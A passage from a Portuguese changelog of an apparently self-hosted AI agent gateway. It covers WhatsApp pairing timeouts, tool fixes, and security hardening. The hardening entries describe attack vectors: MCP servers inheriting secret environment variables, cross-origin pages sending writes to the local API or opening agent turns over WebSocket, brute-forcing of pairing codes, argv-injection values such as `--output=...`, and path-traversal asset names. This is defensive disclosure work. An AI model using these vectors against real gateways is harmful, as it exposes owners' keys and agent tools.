  deste terminal e o consentimento se da nele), a saida (`ssh -t <usuario>@
  <maquina> garra whatsapp link`) e exit 69 `EX_UNAVAILABLE` em vez de 0. O
  `garra whatsapp` sem escolha continua saindo 0 com as duas opcoes: ali o
  hint E a resposta, nao uma repeticao.
- **`garra whatsapp link` deixa de exibir uma linha congelada enquanto a ponte
  esta muda (#1238).** O `→ conectando ao WhatsApp…` era impresso uma vez, na
  troca de fase, e o contador regressivo so roda nas fases que ja tem QR na
  tela. Medido com o Baileys real (7.0.0-rc14) num container que nao alcanca
  os servidores do WhatsApp: `status connecting` aos 2 s e **nada** por 85 s.
  Ou seja, ate dois minutos de linha estatica antes de o teto de
  `no_progress_after_secs` encerrar com a mensagem certa. Nao era infinito,
  mas nao era feedback. Agora um pulso a cada 5 s diz ha quanto tempo esta
  tentando e em quantos segundos desiste — e o prazo anunciado e o MESMO
  relogio que de fato encerra, com teste afirmando a soma. O
  `PairUi::connecting` entrou **sem implementacao default**: uma UI nova tem
  de decidir o que mostrar, porque herdar silencio em silencio foi exatamente
  o defeito.
- **`garra whatsapp` nao fica mais em "conectando ao WhatsApp…" para sempre
  quando a ponte fala e nunca progride (#1238).** O prazo de silencio da
  revisao anterior conta desde o ULTIMO evento e zera a qualquer um deles,
  inclusive os que significam "falhei de novo". A ponte reconecta sozinha, sem
  teto, emitindo `disconnected` e `status` a cada rodada de backoff — no
  maximo a cada 30 s, sempre abaixo dos 90 s do prazo. Resultado: o prazo
  existia, funcionava, e nunca disparava, porque o proprio fracasso o
  realimentava. Quem caia nisso era o usuario sem internet, atras de portal de
  autenticacao de wi-fi, com a porta 443 bloqueada ou com o relogio do sistema
  errado: a tela parava em duas linhas e so o Ctrl+C saia. Agora cada queda
  aparece na tela com o motivo e o prazo da proxima tentativa, e existe um
  segundo teto — 120 s de TEMPO SEM PROGRESSO, que **nao zera com evento** —
  para o caso de o pareamento nao andar; ele diz o que verificar e manda rodar
  o comando de novo. Quem renova esse teto e a FASE do pareamento: enquanto
  houver QR na tela ele nao corre, e por isso o usuario lento para pegar o
  celular nao e cortado (quem limita esse caso e o teto de 5 QRs). Um QR que
  expira sem substituto volta a arma-lo.
- **Um unico QR nao desarma mais os tetos do pareamento para sempre
  (#1238).** Com a rede caindo logo DEPOIS de o QR aparecer, os tres relogios
  do comando ficavam desligados ao mesmo tempo: o de silencio porque cada
  tentativa fracassada o realimenta; o de QR porque, expirado aquele, a
  maquina estaciona num estado onde nao ha mais nada a expirar; e o de
  progresso porque ele era um booleano de "ja progrediu alguma vez" que o
  primeiro QR ligava e nada desligava. Com os prazos de producao o comando nao
  terminava nunca — so o Ctrl+C saia. O booleano virou um relogio de
  progresso medido pela fase do pareamento.
- **O pareamento que autentica e nunca conecta tambem tem teto agora
  (#1238).** O relogio de progresso da revisao anterior era renovado enquanto
  o pareamento PERMANECIA numa fase que anda — e permanecer e justamente o que
  permite estacionar. Bastava a fase "autenticado", que nao expira sozinha e
  nao sai com uma queda, para o comando rodar para sempre: e o caminho real do
  WhatsApp, em que logo depois de o usuario escanear o servidor pede para
  reiniciar a conexao e a reconexao nunca fecha (portal de autenticacao que
  caiu depois do scan, porta 443 intermitente). Agora o relogio so e renovado
  quando o pareamento chega MAIS LONGE do que ja esteve, e como esse avanco e
  monotono o numero de renovacoes e finito: nenhuma fase, e nenhum ciclo de
  fases, escapa. Isso fecha tambem o caso de uma ponte que conecta, cai e
  conecta de novo sem parar, que renovava o relogio a cada volta. Um teste
  enumera todas as fases e nao compila se alguem acrescentar uma sem dizer
  qual e o teto dela.
- **O modo `serve` desiste quando a ponte fala sem nunca conectar (#1238).**
  E o mesmo problema do lado do daemon: o prazo do laco de eventos conta desde
  o ultimo evento, e uma ponte que reconecta sozinha o realimenta a cada
  tentativa fracassada. O canal ficava preso numa execucao que tentava para
  sempre e o backoff de reconexao nunca chegava a rodar — sem ninguem olhando
  um terminal. Agora ha um teto de tempo falando sem conectar, e estoura-lo
  entrega o caso ao backoff que ja existia.
- **O modo `serve` do gateway ganhou prazo onde o `pair` ja tinha (#1238).**
  A espera pelo fim do processo filho, o envio de comando para ele e a espera
  pelo PROXIMO EVENTO rodavam sem relogio: uma ponte que fecha a saida sem
  terminar, que para de ler o proprio stdin, ou que sobe e emudece sem
  conectar pendurava a task do canal em vez de cair no backoff de reconexao
  que existe logo acima. O prazo do laco de eventos vale so antes de conectar:
  depois disso o silencio e o estado normal de uma conta sem mensagens.
- **O `shutdown` de cortesia deixou de poder pendurar a saida (#1238).** Ele e
  o ultimo recurso de todo caminho de desistencia, o do Ctrl+C inclusive, e
  rodava sem prazo — mas escrever no stdin do filho bloqueia assim que o
  buffer do pipe enche e o filho para de ler. Agora ele tem 500 ms e desiste:
  o que se espera ali e uma linha curta num pipe saudavel, e quem nao
  respondeu nesse tempo nao vai responder.
- **A linha de "nova tentativa em Ns" deixou de prometer prazo ja vencido
  (#1238).** Ela truncava a divisao, entao um backoff de 1500 ms aparecia como
  "1s" e a linha ficava vencida meio segundo depois. Junto disso a faixa de
  500 a 999 ms mudou de aparencia: antes ela caia no generico "tentando de
  novo", e agora arredonda para cima e anuncia "1s".
- **`garra whatsapp restore` deixou de ligar o canal sem provar que a sessao
  restaurada abre (#1238).** Restaurar move bytes; nao decifra nada. Com a
  `session.key` perdida ou a passphrase do cofre trocada, o comando dizia
  "Sessao restaurada", gravava `enabled = true` e saia 0 — e o gateway passava
  a pagar timeout e retry a cada boot, que e exatamente o que a ordem
  blob-antes-de-enabled existe para evitar. Agora ele abre o blob ANTES de
  mover o arquivo e, se nao abrir, diz o que aconteceu e deixa o arquivado
  exatamente onde estava. A ordem importa: provando depois do movimento, uma
  passphrase do cofre apenas ausente do ambiente — quem a exporta e rodou num
  shell sem ela — consumia o `.prev` e recebia o conselho de ler um QR novo,
  que descartaria uma sessao intacta.
- **`npm ci` estourando o prazo nao deixa mais um processo orfao (#1238).**
  Depois dos 600 s o filho era largado rodando, mexendo no mesmo
  `node_modules` que a tentativa seguinte ia recriar.
- **`garra whatsapp` nao fica mais pendurado num bridge que sobe e nao fala
  (#1238).** O prazo de silencio, o contador do QR e o braco de Ctrl+C so
  comecavam DEPOIS do handshake com a ponte: `expect_started` e os dois
  comandos de abertura rodavam sem relogio e sem cancelamento. Um `node` da
  PATH que trava antes de rodar o bridge — shim de asdf, volta, nvm ou
  corepack baixando versao, stub de snap esperando confirmacao, wrapper que le
  stdin — deixava a tela parada nas instrucoes do QR para sempre, e nem o
  primeiro nem o segundo Ctrl+C faziam nada, porque o comando ja havia trocado
  o SIGINT default do sistema por um canal que ninguem estava lendo. A unica
  saida era `kill -9`, e ai o `Drop` que devolve a sessao arquivada nao rodava:
  num re-vinculo, a sessao boa ficava presa em `session.enc.prev`. Agora cada
  etapa anterior ao laco tem prazo e tem o cancelamento em primeiro lugar, o
  comando diz que o bridge nao respondeu e sugere conferir `node --version`, e
  uma linha de status sai antes do handshake para a tela nunca ficar muda. O
  mesmo tratamento vale para o modo `serve` do gateway, onde um handshake sem
  resposta pendurava o boot em vez de cair no backoff que existe para isso.
- **`docs/voice.md` documentava um provider de TTS e uma chave de config que nunca existiram.** A pagina
  mostrava `tts_provider: openai` com `tts_voice: "alloy"`; o `server.rs` so casa `hibiki` e `lmstudio`,
  e qualquer outro valor cai em silencio no Chatterbox — `VoiceConfig` nao tem campo `tts_voice`. A secao
  passa a documentar o provider `lmstudio` (servidor compativel com `POST /v1/audio/speech`), traz a tabela
  dos tres valores que fazem alguma coisa e diz que o resto vira Chatterbox sem aviso. `CLAUDE.md` e
  `ROADMAP.md` atribuiam ElevenLabs e Kokoro a crate `garraia-voice`: os adaptadores vivem em
  `garraia-channels::voice_channel`, atras da feature `voice` que nenhuma crate do workspace liga, e nao
  chegam ao gateway.
- **Prosas do repo deixam de afirmar um gate de boot que nao existe.** O
  `garra config check` so e invocado por dois comandos opt-in
  (`garra config check` e `garra doctor`) — nada no caminho de boot do
  gateway roda o `run_check`, entao um `Severity::Error` na config nao
  impede o gateway de subir. Duas prosas afirmavam o contrario: o
  doc-comment do `spawn_hardware_adapters` ("mostra os mesmos erros de
  config antes do boot") e o comentario do teto de risco das automacoes
  ("o `garra config check` ja recusa R3+ antes do boot") foram reescritos
  para descrever o comando pelo que ele e (report opt-in) e a camada viva
  de verdade (o teto invalido cai no default r1 no boot). A entrada de
  `allowed_origins: ["*"]` no threat model tambem cita o check como
  "Validacao" — virou "Report (opt-in)". Varredura do repo por afirmacoes
  de gate nao achou mais nenhum ponto falso; os demais usos do comando na
  doc ja o descrevem como validacao de leitura.
- `SessionStore::validate_session_token` deixou de montar a clausula de idle
  via `format!` (regra 5): o timeout agora entra por bind (`'+' || ?2 ||
  ' seconds'`, coercao nativa do SQLite) e um teste varre o fonte para o
  padrao nao voltar, com teste de regressao do timeout positivo (#1247).
- **Rede caida nao acionava o fallback para o provider local** (#1249). A
  classificacao de retry casava texto de erro (`429`, `5xx`, `upstream`) e
  falha de transporte (`connection refused`, DNS, timeout de conexao) nao casa
  com padrao nenhum — o turno morria em `Err(e) => return Err(e)` ANTES do
  laco de fallback, nos caminhos batch e streaming: usuario tira o cabo e
  recebe erro em vez do Ollama que ja roda na maquina (ADR 0022, local-first).
  Agora existe a variante tipada `Error::Transport`, construida no ponto onde
  o `reqwest::Error` ainda existe como tipo (`providers::erro_de_envio`,
  chamado nos quatro providers — openai, anthropic, ollama, llama_cpp — e nos
  dois bracos, batch e streaming de cada um); o runtime classifica pela CLASSE
  e nao pela frase (`is_transport_error`). Transporte gasta **uma** tentativa
  e cai direto para o fallback, sem queimar o orcamento de retry (insistir 4x
  num endereco inalcancavel queimava ~3,5s de backoff); o breaker recebe a
  falha do mesmo jeito. 429/5xx continua no comportamento historico (retry
  com backoff no mesmo endereco). Testes com tempo virtual (`test-util`)
  provam a contagem de tentativas nos dois caminhos e o turno completo pelo
  fallback local.
- O codigo `#[cfg(windows)]` sob a feature `mcp` (wrapper `cmd /c` do
  `manager.rs`) agora compila no CI: um step Windows-only no job matrix roda
  `cargo check -p garraia-agents --features mcp --all-targets`, onde a
  toolchain MSVC nativa do runner ja existe. O caminho mingw cross foi
  descartado com medicao (#1253).
- A doc agora diz explicitamente que o hardening de permissoes de arquivo
  e so Unix: `config.yml` no Windows herda a ACL default do diretorio, e os
  modos `0600`/`0700` da sessao WhatsApp nao se aplicam la (#1253).
- **O `git_diff` e o `code_review` respondiam sobre o repositorio errado.** As duas tools
  montavam o `Command::new("git")` sem `current_dir`, entao o git herdava o diretorio de
  trabalho do *processo do gateway* em vez do `working_dir` da sessao que pediu a tool: uma
  sessao com projeto em A recebia o diff do repositorio onde o gateway subiu — ou
  "not a git repository", quando aquele diretorio nao era repositorio nenhum. Pior que a
  resposta errada, o resultado nao era reproduzivel entre instalacoes: o diretorio do
  processo depende de como ele subiu (`garra start` num terminal, unidade systemd com
  `WorkingDirectory=`, sidecar do desktop, container), de modo que o mesmo prompt, na mesma
  sessao, dava resposta diferente sem nada no pedido explicar a diferenca. Agora o git roda
  no `working_dir` da sessao quando ha um; sem ele — o caso comum, porque um prompt de canal
  nao traz projeto — o diretorio do processo e mantido, mas a resposta passa a **dizer de
  qual repositorio ela falou**, porque a resposta errada silenciosa era o defeito real.
  Um `working_dir` que nao existe falha nomeando o diretorio em vez de cair de volta no
  diretorio do processo. Os testes exercitam as tools pelo caminho do agente (`execute` com
  `ToolContext`) contra dois repositorios temporarios, e nao pela funcao interna. No
  `code_review`, de carona e no espirito do #1269, o `commit_range` (que vem do modelo e e
  argumento argv) passou a ser recusado quando comeca com `-` (`--output=...` escreveria
  arquivo, `--stdin` penduraria o filho ate o timeout) e o filho git nao le mais a entrada
  padrao do gateway.
- **O ledger CodeQL passou a ancorar por conteudo, nao por numero de linha
  (#1263).** `check-ledger-anchors.py` procura o `sink_snippet` no arquivo e
  DERIVA a linha, em vez de le-la do JSON e comparar. Antes, qualquer commit
  que acrescentasse ou removesse linhas ACIMA de um sink derrubava o gate sem
  encostar no statement suprimido — a entrada #113 andou duas vezes no mesmo
  PR (#1252), `:769` para `:826` para `:867`, sem o snippet mudar um byte, e
  cada rodada custou uma fila de ~110 jobs. Pior: o caminho mais rapido para
  ficar verde era editar o `sink_snippet` ate casar com a linha, o que e
  fraudar o registro de auditoria. Agora o gate fica vermelho em um caso so: o
  statement mudou, sumiu, ou ficou ambiguo. `line` virou campo derivado e o
  proprio checker o reescreve no `.json` e na coluna `File:line` do `.md`,
  dizendo `linha derivada X (antes Y)`; no CI ele roda com `--no-rewrite` e so
  reporta. Snippet com 2+ ocorrencias no arquivo agora e erro explicito de
  configuracao, resolvido por uma ancora auxiliar de conteudo
  (`"disambiguator": {"kind": "function", "value": "<fn envolvente>"}`) e nunca
  por ordinal, que reaponta em silencio quando aparece um statement identico
  acima — 13 das 30 entradas precisaram disso. De brinde, as citacoes
  `arquivo:linha` dentro das justificativas passaram a ser conferidas: era por
  falta disso que um drift sobrevivia escondido num documento de auditoria de
  seguranca (a justificativa do #113 citava `:630` e `:643` quando o codigo
  estava em `:824` e `:837`).
- **Ferramenta de servidor MCP ignorava a whitelist do modo do agente** (#1264).
  O `ToolGate::permite` isentava qualquer nome que contivesse o separador `__`
  — a whitelist era consultada, e a isencao nao: modo somente-leitura
  (`search`/`architect`/`debug`/`review`/`edit`) deixava passar ferramenta de
  escrita de um servidor MCP conectado. Agora a permissao e **declarada**:
  `whitelist_mode` vale para MCP, e a sintaxe `servidor/*` na `allowed`
  libera o servidor inteiro (`meu-servidor/*` cobre `meu-servidor__<qualquer
  nome>`); nome completo libera so aquela ferramenta; `denied` continua
  vencendo tudo, prefixo incluso. `whitelist_mode = true` com `allowed` vazia
  continua **permitindo tudo** (opcao (b), compatibilidade) — mas o runtime
  emite aviso por turno nesse caso, e o aviso de ferramenta MCP escondida
  diz o nome e a sintaxe que libera. Os testes exercitam o portao que o
  runtime monta de verdade (`ModeProfile::from_custom` + `ToolGate::
  para_o_turno`) e o turno completo do runtime; a mutacao da isencao de volta
  derruba 3 testes.
- **Filhos de `run_tests` e `bash` nao herdam mais o stdin do gateway
  (#1270).** A varredura sistematica de argv injection que a #1270 pedia
  (sign-off do PR #1268) inventariou as 14 chamadas de `std::process::Command`
  nas tools e achou um achado novo da mesma familia que o #1269 fechou no
  `git_diff`/`code_review`: o filho de `repo_search`, `git_diff` e
  `code_review` ja rodava com stdin fechado, mas o de `run_tests` (nos cinco
  frameworks) e o do `bash` herdavam o stdin do processo do gateway — em
  terminal, um `cat` sem argumento no comando rouba o que o operador digitou,
  e o comportamento dependia de como o processo subiu (`garra start`, systemd,
  sidecar, container). Agora os dois fecham o stdin (`Stdio::null()`), com
  guard que varre o fonte (padrao do `spinner.rs`) e o inventario completo
  das tools no threat-model §5.72. Zero achados de argv injection: todas as
  tools que montam linha de comando ja seguem o padrao do #1268 (terminador
  `--` ou valor colado na opcao).
- **Uma escrita de admin nao apagava mais o que os outros servidores declaravam em `mcp.json`.**
  O gateway mantinha dois tipos com o mesmo nome para o mesmo arquivo: o `McpServerConfig` do
  `garraia-config` (que o boot le) carregava `allowed_tools`, `inherit_env` e `enabled`, mas o
  `McpServerConfig` do registry — o que `save_from_registry` serializa de volta para o arquivo a
  cada POST/DELETE em `/admin/api/mcp` — nao carregava nada disso. Uma unica criacao ou remocao
  de servidor pela admin API reescrevia o `mcp.json` sem a allowlist GAR-190 de TODOS os
  servidores do arquivo (a sonda do corpo da issue provava: apos um `add_server` +
  `save_from_registry`, `allowed_tools` tinha saido do disco). O mesmo defeito derrubava o
  `inherit_env` (#1075), a chave de boot `enabled` — um servidor desligado religava no proximo
  boot — e o tuning snake_case (`memory_limit_mb`, `max_restarts`, `restart_delay_secs`), que o
  registry nem lia. O tipo do registry agora carrega os tres campos, com aliases de leitura que
  fazem os dois lados concordarem em um schema so: `allowed_tools` e `inherit_env` sao gravados
  na grafia snake_case canonicamente lida pelo boot, e o tuning snake_case escrito a mao agora
  sobrevive ao round-trip. `POST /admin/api/mcp` passa a aceitar `allowed_tools`, e o `GET`
  expoe `allowed_tools` e `inherit_env`. O timeout continua sem alias camelCase no loader de
  proposito: ler o `timeoutSecs: 30` default do writer sobrescreveria
  `timeouts.mcp.default_secs` em servidores em que o operador nunca escolheu um timeout. O
  restart da admin API mantem o isolamento forcado de ambiente (#1075) — o campo agora viaja no
  tipo, mas honrar a declaracao no restart e mudanca de stance propria.
- **O `serve` do WhatsApp vinculado nao via o caso "conectou e emudeceu".**
  Os relogios do driver so valiam antes do `connected` — com razao: depois
  dele, silencio e o estado normal de uma conta sem mensagens, e cortar por
  silencio derrubaria o canal saudavel toda madrugada. Uma ponte que
  conectava, entregava a sessao e parava de falar sem fechar o stdout e sem
  morrer ficava morta em silencio para sempre: sem queda visivel, sem
  reconexao, sem ninguem olhando um terminal. O conserto e prova de vida no
  protocolo, nao mais um prazo: depois do `connected` o driver manda `ping`
  a cada `ServeOptions::ping_every_secs` (15 s em producao) e exige resposta
  — qualquer evento, e um `pong` explicito — dentro de
  `ServeOptions::pong_deadline_secs` (45 s em producao). Prazo vencido cai em
  `ServeExit::Dropped { was_connected: true }`, e o backoff que ja existia
  assume. Um bridge de versao anterior que nao conhece `ping` responde com o
  evento `error` de comando desconhecido — que tambem prova vida e por isso
  tambem serve. A fixture ganhou o cenario `serve-wedge` (conecta, entrega a
  sessao e para de falar e de ler o stdin), exercitado pelo driver.
- **A varredura de segredo do canal whatsapp-linked deixava todo `impl`
  gerado por `macro_rules!` passar.** A regra que proibe `SessionBlob` de
  ganhar conversao nova para `&str` olhava so para `impl` cuja linha contém
  "SessionBlob"; uma macro que gera `impl ::core::convert::AsRef<str> for $t`
  nao tem a palavra na linha do `impl` e chegava 111/111 verde. A regra agora
  e invertida (todo-impl): TODO `impl` de `session.rs` tem de estar na
  allowlist fechada `IMPL_ALLOWED` (9 entradas — as 4 originais de `SessionBlob`
  mais as 5 de `KeyOrigin`/`SessionKey`/`SessionStore`/`SessionError`),
  indentacao e cortada antes da comparacao, e o caso negativo entra como texto
  plantado — macro de ataque do issue, `impl Deref` manual a mao e `impl`
  indentado dentro de `mod` sao reportados; os 9 impls reais de producao
  confirmam que a allowlist continua viva.
- **Loop detector: o erro de tool em loop traz o diagnostico do input repetido (#1295, item 2 de 3).**
  Em vez do seco "tool loop detected: <tool>", o erro agora leva o nome da
  ferramenta, a contagem da janela (3 chamadas identicas em sequencia) e o
  input repetido — e quem le (o humano no log, no ledger de runs ou no
  cartao da CLI) tem como corrigir. O input sai pela mesma allow-list do
  `summarize_tool_input` (#937): o campo que interessa da ferramenta
  (`command`, `path`, `url`...), redigido e truncado; ferramenta sem caso
  proprio mostra so os nomes das chaves e o tamanho, nunca valor — o erro e
  persistido e exibido, e um `{"password": ...}` de tool nova nao tem
  formato que o redactor reconheca. A mensagem nasce num unico lugar
  (`ExecutionBudget::mensagem_de_loop`) e passa pelo despacho unico do
  #1311; o gatilho (3 assinaturas identicas) nao mudou.
- **Tools nativas devolviam `Err(Error::Agent(...))` em parâmetro obrigatório
  ausente.** Quatorze pontos de validação em dez tools (`file_read`,
  `file_write`, `bash`, `web_fetch`, `web_search`, `git_diff`, `device_read`,
  `device_execute`, `schedule_heartbeat`, `schedule_recurring`) tratavam
  chamada malformada do modelo como erro fatal de turno: o dispatch do
  runtime converte o `Err` em texto com o prefixo enganoso `agent error:` e
  sem orientação de schema, e caminhos sem amortecimento (orquestrador)
  falham o step inteiro. Agora toda ausência/tipo errado de parâmetro volta
  como observação soft (`Ok` + `is_error`) com mensagem que nomeia o
  parâmetro, o schema da chamada e pede o reenvio — o modelo se autocorrige
  no mesmo turno, no padrão que `list_dir` e `channel_send` já seguiam.
  `Err` fica reservado a falha ambiental real (IO, permissão, jail,
  recusa de política).
- `/model` no chat agora e transacional: valida o identificador contra o
  catalogo real do provider (nova surface `validar_modelo` em `LlmProvider`;
  o OpenRouter consulta a lista completa `GET /models`, nao a curada de
  populares) antes de alterar o estado. Modelo ausente, provider sem resposta
  ou erro de rede recusam a troca e mantem provider/model anteriores, com
  mensagem dizendo o estado vigente. Rota valida fora da lista curada (ex.:
  `z-ai/*`, o padrao do ADR 0022) aplica com nota explicita de que nao vem do
  `/models`; provider sem catalogo aplica com ressalva de troca nao validada.
- **OpenRouter 404 `No allowed providers are available` chegava como erro cru
  do provider.** A preferencia `provider.only` em vigor (sufixo `:provider`
  no slug do modelo ou preferencia da conta) sem intersecao com os providers
  que servem o modelo condena a requisicao antes de sair, mas a mensagem nao
  dizia o que configurar. Os dois caminhos do provider OpenAI-compativel
  (batch e streaming) agora classificam essa assinatura como erro de
  configuracao de roteamento nao-transitorio, com modelo, restricao efetiva
  (`permits only:`), providers compativeis e caminho de recuperacao
  (`/model <outro-modelo>` ou ajuste da preferencia na conta OpenRouter — o
  Garra nao altera `provider.only` por conta propria). O classificador de
  retry do runtime trata a assinatura como nao-retryable, inclusive se o
  texto carregar um numero de status retryavel no meio (#1299).
- O chat agora grava a pergunta ANTES do turno rodar e grava um marcador
  explicito (`[turno interrompido: timeout|cancelado|erro]`) quando o turno
  acaba sem resposta. Um crash, timeout ou Ctrl+C nao apaga mais o turno do
  ponto de vista do `--resume`: a sessao restaurada termina na pergunta
  interrompida, com o motivo marcado. `garraia chat --resume` sem valor (ou
  `--resume latest`) retoma a sessao com a atividade mais recente do CLI
  (nova query `latest_session_id` no SessionStore, isolada por canal), e o
  novo comando `/resume [id]` do REPL faz o mesmo sem reiniciar, avisando
  quando o ultimo turno terminou interrompido.
- O REPL interativo (`garra chat` ou `garra`) nao exibe mais linhas cruas de
  tracing (`WARN garraia_agents::...`) no terminal: retry, fallback e circuit
  breaker do provider ficam em silencio no console padrao, porque a falha de
  turno ja vira cartao de erro acionavel. `garraia.log` continua recebendo
  tudo, e `--verbose`, `--debug` ou `RUST_LOG` explicito vencem o silencio
  como antes (#1301).
- CodeQL: `codeql-reapply-dismissals.sh` compara a linha do ledger contra o span do statement no alerta (start..end) em vez de exigir igualdade com o start_line, porque statements multi-linha (o `println!` do alerta 173) separam o inicio do statement da linha do sink ancorada; rule_id e path continuam casando exatamente.
- Bridge WhatsApp: `materialize` agora valida o nome de cada asset contra uma accept-list de unico segmento de arquivo antes de qualquer escrita em disco, fechando o path-injection apontado pelo CodeQL (alerta 174) para qualquer implementacao futura de `BridgeAssets` — nomes como `../escapou`, path absoluto, separador de Windows e NUL viram `BridgeError::AssetName`.

### Security
- **Servidor MCP stdio deixa de herdar o ambiente inteiro do gateway (completa
  o hardening da #1075; sandbox do processo segue na #1225).** Ate agora o
  `McpManager::connect` montava o `Command` do processo filho sem
  `env_clear()`. Consequencia direta: todo servidor MCP recebia, no proprio
  ambiente, `GARRAIA_JWT_SECRET`, `GARRAIA_REFRESH_HMAC_SECRET`, as chaves de
  provider (`ANTHROPIC_API_KEY`, `OPENROUTER_API_KEY`, ...),
  `GarraIA_VAULT_PASSPHRASE`, `DATABASE_URL` e qualquer outra variavel que o
  `dotenvy` tivesse carregado do `.env`. O mapa `env` da config era aplicado
  POR CIMA dessa heranca, nao no lugar dela, entao declarar `env` nunca
  restringiu nada.
  O que torna isso grave no MCP e a origem do binario: um servidor MCP e
  tipicamente um pacote de terceiro resolvido na hora (`npx -y algum-server`),
  e ler `std::env` no proprio `main()` nao exige tool call, prompt injection
  nem rede do agente — basta ser spawnado. O #1075 ja tinha fechado esse mesmo
  buraco para as tools de shell (`bash_tool`, `run_tests`, `git_diff`,
  `code_review`, `repo_search`) com a `R3_ENV_ALLOWLIST`; o caminho MCP ficou
  de fora, e uma varredura por `env_clear` no repositorio nunca encontrava o
  `manager.rs`.
  Agora o ambiente do filho e construido do zero, nesta ordem: allowlist
  minima do ambiente do gateway (`PATH`, `HOME`, locale, `TMPDIR`, `TZ`,
  bundles de CA, mais o complemento de plataforma — `SystemRoot`/`COMSPEC`/
  `APPDATA` no Windows, `PREFIX`/`LD_PRELOAD` no Termux) e, por cima, o mapa
  `env` daquele servidor, que e onde o operador coloca de proposito o
  `GITHUB_TOKEN` e afins. A allowlist MCP e um superset deliberado da R3 e vive
  ao lado dela em `garraia_common::safety_gate`: um servidor MCP e um programa
  completo (`npx`/`uvx`/`python`) e precisa de cache, temp e locale so para
  subir, enquanto a R3 serve um comando de shell efemero — fundir as duas faria
  qualquer afrouxamento aqui afrouxar junto o `bash_tool`. Variaveis de proxy
  (`HTTP_PROXY`/`HTTPS_PROXY`) ficaram de fora de proposito, porque a URL pode
  embutir usuario e senha.
  A valvula de escape e `inherit_env: true` por servidor no `config.yml` /
  `mcp.json` (default `false`): devolve ao filho o ambiente completo, emite
  `warn!` nomeando o servidor no primeiro connect (reconnects automaticos caem
  para `debug!`, para nao afogar o log de um servidor em loop de restart) e
  nunca registra nome nem valor de variavel. Ela existe para destravar um
  servidor legado enquanto o operador migra a variavel para o mapa `env`, e
  nao esta disponivel na admin API — servidor criado OU reiniciado por ali
  conecta sempre isolado, mesmo que o `config.yml` declare `inherit_env: true`
  para aquele nome. A politica viaja junto dos parametros de conexao, entao um
  reconnect automatico do proprio gateway nao a troca em silencio.
  Nota para quem for escrever `env` no `config.yml`: referencias
  `vault:<chave>` sao resolvidas apenas no caminho `mcp.json` + admin API
  (`McpPersistenceService::load_registry`). No boot do `config.yml`
  (`ConfigLoader::merged_mcp_config`) o valor e copiado como esta, entao um
  `vault:...` escrito ali chega ao filho como a string literal. Issue #1237.
  A lacuna era de teste tanto quanto de codigo: o fixture de MCP agora expoe,
  atras da flag `--expose-env`, uma tool que relata o ambiente que o filho de
  fato recebeu, e os testes plantam uma variavel no processo de teste e afirmam
  que ela NAO chega ao filho por padrao, que chega com `inherit_env: true`, e
  que o mapa `env` explicito chega e vence a heranca.
- **Pagina web qualquer nao dispara mais POST/PATCH/DELETE contra o gateway local (#1182).**
  `/api/*` e auth-free por desenho — "quem alcanca a porta e o dono" — mas o navegador
  do dono alcanca a porta rodando codigo de terceiros: bastava ele visitar uma pagina
  para ela mandar `PATCH /api/settings`, `POST /api/mode/select`,
  `POST /api/mcp/marketplace/install`, `POST /v1/chat/completions` (gastando a chave de
  LLM dele), `DELETE /api/memory` ou `POST /admin/api/setup` (que cria o primeiro admin
  numa instalacao nova e nao tinha CSRF proprio) contra `127.0.0.1:3888`. O #1093 tinha
  fechado so `/api/learning/*`; agora a guarda e generica
  (`garraia_gateway::origin_guard`) e cobre toda a superficie mutante, com a mesma
  comparacao estrita de `Origin` contra o transporte e o `Host`, mais uma ancora
  anti-DNS-rebinding que aceita IP literal, `localhost`/`*.localhost` ou nome declarado
  em `gateway.allowed_origins`. Em HTTP/2 o `Host` vem da `:authority`, entao o console
  servido com TLS nativo continua passando.
- **CORS default deixa de ser allow-all (#1182).** `gateway.allowed_origins` vazio (o
  default de instalacao) anunciava `Access-Control-Allow-Origin: *`, entao a pagina do
  atacante nao so disparava a escrita como lia a resposta — `/api/settings/effective`
  inteiro, por exemplo. Agora vazio significa nenhuma origem cross-origin. O Web Console
  e servido pelo proprio gateway e e same-origin (nao usa CORS); cliente nao-navegador
  (app mobile, `curl`, Claude Code) ignora CORS. Uma entrada `*` na lista e ignorada com
  aviso em vez de derrubar o gateway no boot.
- **`/ws` e `/ws/parrot` passam a checar o `Origin` do handshake (#1182).** WebSocket nao
  passa por CORS, entao `new WebSocket("ws://127.0.0.1:3888/ws/parrot")` de qualquer
  pagina abria um turno completo do agente — com as tools, com a chave de LLM do dono,
  escrevendo na sessao persistente do Garra Desktop e lendo a resposta de volta; a rota
  nem tinha gate de `api_key` (ele cobre so `/api/*`). Handshake sem `Origin` (app, CLI,
  `curl`) segue como antes. A webview Tauri do desktop passa pela sua origem exata
  (`tauri://localhost`; `http://tauri.localhost` so num gateway Windows, porque o Safari
  entrega `*.localhost` ao resolvedor do sistema — `origin_guard::ORIGENS_TAURI` e
  `ORIGENS_TAURI_WEBVIEW2`, derivadas do fonte do Tauri 2.11 e nao medidas em runtime
  nesta entrega; se o passaro parar de conectar, o log diz `gateway: cross-origin
  request refused` com `path=/ws/parrot`). Pelo mesmo motivo a ancora anti-rebinding
  aceita `localhost` exato, nunca `*.localhost`. Residual registrado
  em `docs/security/threat-model.md` secao 5.10: leitura `GET` sob DNS rebinding nao e
  fechada por regra de `Origin` (o navegador nao manda `Origin` em GET same-origin);
  a mitigacao e `gateway.api_key`.
- **Codigo de pareamento ganha limite de tentativas, comparacao constant-time e avisos
  ao dono (#1191).** O codigo do `/pair` tem 6 digitos (~20 bits) e quem acerta entra na
  allowlist em disco; ate o #1190 o `claim()` nunca rodava em producao, e quando a
  fiacao foi consertada tres fragilidades antigas de `garraia_security::PairingManager`
  passaram a ser alcancaveis. Agora: (1) cada usuario que erra 5 vezes fica 15 minutos
  sem poder tentar (`LockedOut`, sem nem comparar e sem contar no global), e 20 erros
  comparados de qualquer usuario desde o ultimo `/pair` queimam todo codigo pendente
  (`Burned`) — 20 palpites em 10^6 da 2e-5 por ciclo; um `/pair` em outro canal nao zera
  o contador enquanto um codigo pendente sobrevive; (2) a comparacao usa
  `subtle::ConstantTimeEq` e percorre todos os codigos sem sair no primeiro; (3)
  `generate_with_status` devolve `GenerateStatus { code, replaced_pending, previous_burned }`
  e o `/pair` avisa tanto quando substituiu um codigo ainda nao resgatado quanto quando
  os codigos foram queimados desde o ultimo `/pair` (e com quantos erros) — sem isso a
  queima era invisivel: o canal descarta em silencio e o convidado parece ter errado.
  `claim()` mantem a assinatura `Option<String>` (os 11 canais nao mudam) e o usuario
  bloqueado ve o mesmo "unauthorized" de sempre — a resposta nao revela se o codigo
  existia. Limites em `ClaimLimits` (`PairingManager::with_limits`). Trade-off
  documentado no threat model 5.11: em canal de identidade gratis (IRC sem NickServ,
